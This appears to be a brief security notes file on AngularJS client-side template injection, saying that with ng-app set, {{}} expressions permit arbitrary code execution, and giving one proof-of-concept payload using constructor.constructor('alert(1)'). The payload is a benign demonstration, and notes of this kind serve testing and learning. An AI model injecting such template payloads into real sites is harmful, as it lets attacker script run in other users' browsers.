---
tags:
  - web
  - security
---
When ng-app is setup in Angular, it is possible for arbitrary code execution using `{{}}`
# Example Payload
```
{{ constructor.constructor('alert(1)')() }}
```